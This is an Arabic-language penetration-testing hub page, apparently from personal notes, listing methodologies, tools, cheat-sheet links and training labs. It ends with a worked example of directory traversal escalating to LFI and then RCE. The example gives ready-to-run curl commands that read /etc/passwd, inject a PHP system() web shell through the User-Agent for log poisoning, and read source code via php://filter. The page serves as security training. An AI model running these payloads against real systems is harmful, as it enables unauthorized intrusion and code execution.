# 🔐 Security & Pentest

القسم اللي بنحفر فيه الأنظمة، بنلاقي الثغرات قبل ما يلاقوها غيرنا، وبنكتب الـ write-ups اللي محدش يقدر يقراها غير اللي فاهم.

> "Offensive security is defensive security done right."

## المنهجيات الأساسية (Methodology)

- **PTES** (Penetration Testing Execution Standard) — الكلاسيكي اللي لسة قوي  
- **OWASP Testing Guide v4/v5** → للويب بشكل خاص  
- **OSSTMM** → إذا بتحب المنهج العلمي والقياسي  
- **Modern 2026 Checklist** → [[Web-App-Pentest-Checklist-2026]] | [[API-Pentest-Checklist-2026]] | [[Internal-Network-Pentest-Checklist]]

### مراحل سريعة (Quick Reference)

1. Pre-engagement & Scoping  
2. Recon & OSINT ([[Recon-Techniques]])  
3. Scanning & Enumeration  
4. Vulnerability Assessment  
5. Exploitation ([[Exploit-Dev-Notes]])  
6. Post-Exploitation & Persistence  
7. Pivoting & Lateral Movement  
8. Data Exfiltration & Cleanup  
9. Reporting ([[Report-Templates]])

## أهم الأدوات في 2026 (Favorites + Modern)

| الفئة                  | الأداة الرئيسية              | بديل قوي                        | استخدام سريع                          | ملاحظات 2026                          |
|-------------------------|-------------------------------|----------------------------------|----------------------------------------|----------------------------------------|
| Recon / OSINT           | Amass / Subfinder             | dnsx + httpx                     | Subdomain + live hosts                 | AI-assisted recon صار شائع            |
| Port Scanning           | Nmap                          | RustScan + Naabu                 | `nmap -sCV -T4 --min-rate 2000`       | Nmap cheat sheet → [[Nmap-Commands]]  |
| Web App                 | Burp Suite Pro / Community    | ZAP + ffuf                       | Active + passive scanning              | Burp still king                        |
| API Testing             | Postman + Burp                | Kiterunner / ffuf --ac           | API schema fuzzing                     | [[API-Security-Checklist]]            |
| Vulnerability Scanner   | Nuclei                        | OpenVAS / Nessus                 | Templates custom                       | Nuclei templates repo ضخم             |
| Exploitation            | Metasploit                    | Cobalt Strike (red team)         | Exploit-DB + custom modules            | AI-assisted exploit dev صاعد          |
| Wireless                | Bettercap / Airgeddon         | hcxdumptool + hashcat            | Wi-Fi 6/6E attacks                     | WPA3 cracking أصعب شوية               |
| Automation / BAS        | Pentera / NodeZero            | AttackIQ / SafeBreach            | Continuous / automated pentest         | PTaaS (Pentest as a Service) رائج     |
| AI-Powered Tools        | PentestGPT / NeuroSploit      | Escape / XBOW                    | LLM-assisted testing                   | Open-source AI pentest boom            |

## Cheat Sheets & Quick References

- [[Nmap-Cheat-Sheet-2026]]  
- [[Burp-Suite-Shortcuts]]  
- [[SQLi-Payloads-Cheat]]  
- [[XSS-Payloads-2026]]  
- [[Reverse-Shells-One-Liners]]  
- [[Linux-Privilege-Escalation-Checklist]]  
- [[Windows-Privilege-Escalation-2026]]  
- [[Active-Directory-Attack-Paths]]  
- [[OWASP-Top-10-2021-vs-2025-updates]]  
- [[MITRE-ATT&CK-Navigator-Quick]]  

→ مجموعة cheat sheets خارجية ممتازة (2025–2026):  
- SANS Posters & Cheat Sheets  
- Top 50 Cybersecurity Cheat Sheets (2025 edition)  
- Nmap Cheat Sheet 2026 (StationX)

## Write-ups & Labs مشهورة (للتدريب)

- HackTheBox / Pro Labs  
- TryHackMe – Offensive Pentesting path  
- VulnHub – OSCP-style machines  
- PentesterLab / PortSwigger Web Security Academy  
- [[My-HTB-Writeups]]  
- [[Proving-Grounds-Notes]]  
- [[Red-Team-Exercise-Logs]]

## مواضيع متقدمة / Hot في 2026

- [[Cloud-Pentest-AWS-Azure-GCP]]  
- [[Kubernetes-Security-Checklist]]  
- [[AI-Model-Poisoning-Attacks]]  
- [[Deepfake-Detection-vs-Generation]]  
- [[Zero-Trust-Bypass-Techniques]]  
- [[Living-off-the-Land-Binaries-2026]]  
- [[EDR-Evasion-Playbook]]

## موارد خارجية قوية (Awesome Lists)

- [sbilly/awesome-security](https://github.com/sbilly/awesome-security) — الكلاسيكي الضخم  
- [mthcht/awesome-lists](https://github.com/mthcht/awesome-lists) — SOC / CTI focused  
- [awesome-cybersecurity-blueteam](https://github.com/awesome-security/awesome-cybersecurity-blueteam)  
- OWASP Cheat Sheet Series  
- PayloadsAllTheThings  

## ملاحظاتي الشخصية

- [[My-Pentest-Workflow-2026]] ← الطريقة اللي بشتغل بيها حالياً  
- [[Tools-Installation-Scripts]] ← bash one-liners لتثبيت كل حاجة  
- [[Bug-Bounty-Tips-Hamza-Style]]

> لو لقيت ثغرة حلوة → اكتبها هنا قبل ما تنساها  
> لو عندك أداة جديدة صارت game-changer → أضفها
## أمثلة عملية واقعية (Practical Real-World Examples)

هنا سيناريوهات شائعة في 2025–2026 مع الخطوات اللي فعلياً بتنجح (أو بتنجح غالباً) في بيئات حقيقية/ labs / bug bounty. كل مثال مع أوامر جاهزة + تفسير سريع.

### 1. اكتشاف واستغلال Directory Traversal → LFI → RCE (Web → Server)

**سيناريو شائع 2026:** تطبيق PHP قديم أو misconfigured Nginx/Apache يسمح بقراءة ملفات خارج الـ web root.

**خطوات عملية:**
```bash
# 1. فحص بسيط بـ ffuf (سريع وفعال)
ffuf -u "https://target.com/index.php?file=../../FUZZ" -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -fc 404 -fs 0 -t 50

# 2. إذا لقيت ../etc/passwd → جرب LFI
curl "https://target.com/index.php?file=../../../etc/passwd"

# 3. تصعيد → Log Poisoning (إذا كان log في مكان يمكن الوصول له)
curl "https://target.com/" -A "<?php system(\$_GET['cmd']); ?>"
curl "https://target.com/index.php?file=/var/log/apache2/access.log&cmd=id"

# 4. أو php://filter لقراءة source
curl "https://target.com/index.php?file=php://filter/convert.base64-encode/resource=index.php"
استمتع بالهجوم الأخلاقي 🩸